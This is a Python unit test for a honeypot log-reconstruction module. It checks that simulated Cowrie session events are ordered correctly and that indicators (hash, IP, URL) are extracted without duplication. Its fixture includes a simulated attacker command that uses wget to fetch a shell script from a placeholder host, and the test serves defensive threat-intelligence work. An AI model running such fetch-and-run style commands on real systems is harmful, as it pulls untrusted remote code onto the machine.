import json
import sqlite3
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "ingestion"))
import reconstruct


def event(second, kind, **extra):
    return {"eventid": "cowrie." + kind, "session": "s1",
            "timestamp": f"2026-12-25T10:00:0{second}.000000Z", **extra}


class ReconstructTest(unittest.TestCase):
    def setUp(self):
        self.db = sqlite3.connect(":memory:")
        self.db.execute("CREATE TABLE sessions(session_id TEXT PRIMARY KEY)")
        self.db.execute("CREATE TABLE events(id INTEGER PRIMARY KEY, session_id TEXT,"
                        " timestamp TEXT, raw_json TEXT)")
        self.db.execute("INSERT INTO sessions VALUES('s1')")
        events = [  # deliberately inserted out of order
            event(4, "session.file_download", url="http://example.com/a.sh", shasum="abc123"),
            event(1, "session.connect", src_ip="203.0.113.5"),
            event(5, "session.closed", shasum="tty-recording-hash"),
            event(3, "command.input", input="wget http://example.com/a.sh"),
            event(2, "login.success", username="pi"),
        ]
        for e in events:
            self.db.execute("INSERT INTO events(session_id,timestamp,raw_json) VALUES(?,?,?)",
                            ("s1", e["timestamp"], json.dumps(e)))

    def tearDown(self):
        self.db.close()

    def test_order(self):
        kinds = [e["eventid"] for e in reconstruct.load_events(self.db, "s1")]
        self.assertEqual(kinds, ["cowrie.session.connect", "cowrie.login.success",
                                 "cowrie.command.input", "cowrie.session.file_download",
                                 "cowrie.session.closed"])

    def test_indicators(self):
        events = reconstruct.load_events(self.db, "s1")
        self.assertEqual(reconstruct.extract_indicators(events), [
            ("hash", "abc123"), ("ip", "203.0.113.5"),
            ("url", "http://example.com/a.sh")])

    def test_saving_twice_does_not_duplicate(self):
        events = reconstruct.load_events(self.db, "s1")
        found = reconstruct.extract_indicators(events)
        reconstruct.save(self.db, "s1", events, found)
        reconstruct.save(self.db, "s1", events, found)
        count = self.db.execute("SELECT COUNT(*) FROM session_indicators").fetchone()[0]
        self.assertEqual(count, 3)


if __name__ == "__main__":
    unittest.main()
